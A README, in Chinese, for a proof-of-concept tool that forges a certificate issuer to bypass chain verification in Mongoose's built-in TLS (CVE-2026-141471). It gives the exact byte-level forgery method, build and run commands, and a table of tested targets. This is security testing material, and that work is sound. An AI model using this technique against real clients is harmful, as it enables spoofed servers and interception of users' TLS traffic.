# tlschain-forge

构造一张“顶着受信 EC CA 的公钥字节、却声明为 RSA”的伪造 issuer，并用它探测 TLS 客户端的证书链校验。针对把验签函数的负数返回值当布尔用的实现（CVE-2026-141471，Mongoose 7.17–7.23）。

只用于你拥有或已获得书面授权的系统与客户端。不要对第三方系统运行。

## 背景

Mongoose 内置 TLS 的 `mg_tls_verify_cert_signature()` 在 RSA 分支解析 issuer 公钥失败时返回 `-1`，调用方写的是 `if (!mg_tls_verify_cert_signature(...))`。`!(-1)` 为假，链内“leaf 由 issuer 签发”这一步被跳过。伪造 issuer 只要满足两件事：

1. 公钥算法 OID 声明为 `rsaEncryption`，让解析走 RSA 分支并失败；
2. 提取出的公钥字节与受信 EC CA 完全相同，让“这张证书就是 CA”的字节比较成立。

`mg_tls_parse_cert_der()` 对 EC 公钥跳过 2 字节（未用位数 + `0x04`），对 RSA 只跳 1 字节（未用位数）。把 BIT STRING 写成 `0x00 || X || Y`，提取结果就是 CA 的 64 字节 `X || Y`，而 RSA 解析必然失败。

## 安装

只需要 Python 3.8+ 与 OpenSSL 命令行：

```sh
git clone git@github.com:guyu223/tools.git
cd tools/tlschain-forge
python3 tlschain_forge.py --help
```

## 用法

### 造链

```sh
python3 tlschain_forge.py forge --ca ca.pem --out forged/
```

输出 `fake-issuer.pem`、`leaf.pem`、`leaf.key`、`chain.pem`（leaf + 伪造 issuer）、`leaf-only.pem`。可选：

- `--keep-point-prefix`：保留 `0x04`，公钥变成 65 字节，作为负向对照；
- `--no-ca`：去掉扩展，伪造 issuer 不再是 CA；
- `--cn`：leaf 的 CN/SAN，默认 `localhost`。

### 起服务端

```sh
python3 tlschain_forge.py serve --port 18443 --chain forged/chain.pem --key forged/leaf.key
```

只启用 TLS 1.3，打印解密后的请求，回固定的 HTTP 200。

### 探测客户端

```sh
python3 tlschain_forge.py probe --ca ca.pem --port 18443 \
  --client-cmd 'your-client tcp://localhost:{port} {ca}'
```

起服务端、执行客户端命令（`{port}`、`{ca}` 会被替换）、按 `--ok-regex` 判定，输出 `VERDICT: ACCEPTED` 或 `REJECTED`。

## 验证目标

| 目标 | 命令 | 结论 |
|---|---|---|
| Mongoose 7.18 内置 TLS | `build/client-718 tcp://localhost:{port} {ca}` | ACCEPTED |
| Mongoose 7.24 内置 TLS | `build/client-724 tcp://localhost:{port} {ca}` | REJECTED |
| OpenSSL `s_client` | `echo \| openssl s_client -connect 127.0.0.1:{port} -CAfile {ca} -tls1_3 -brief` | REJECTED |

OpenSSL 输出 `Verification error: self-signed certificate`：伪造 issuer 不能当 RSA 公钥用，正常实现会在此终止。

## 范围与边界

- 受信 CA 必须是 EC；RSA CA 的公钥字节既与 CA 相同又解析失败，结构上做不到。
- 版本与配置相关：Mongoose 7.22/7.23 单张 CA 已不命中，只有 ≥2 张 CA 的 PEM bundle 仍走字节比较短路。
- 返回 `bool` 或把负数当失败的实现不受影响。
- 主机名校验由攻击者 leaf 的 SAN 满足，不构成额外门槛。

## 实测

参考文章 `20261208_CVE-2026-141471_验签返回负一_Mongoose把公钥解析失败当成了通过_六段式.md`（随文章交付的 `20261208_mongoose-tls-lab/` 里有完整矩阵与 gdb 记录）。
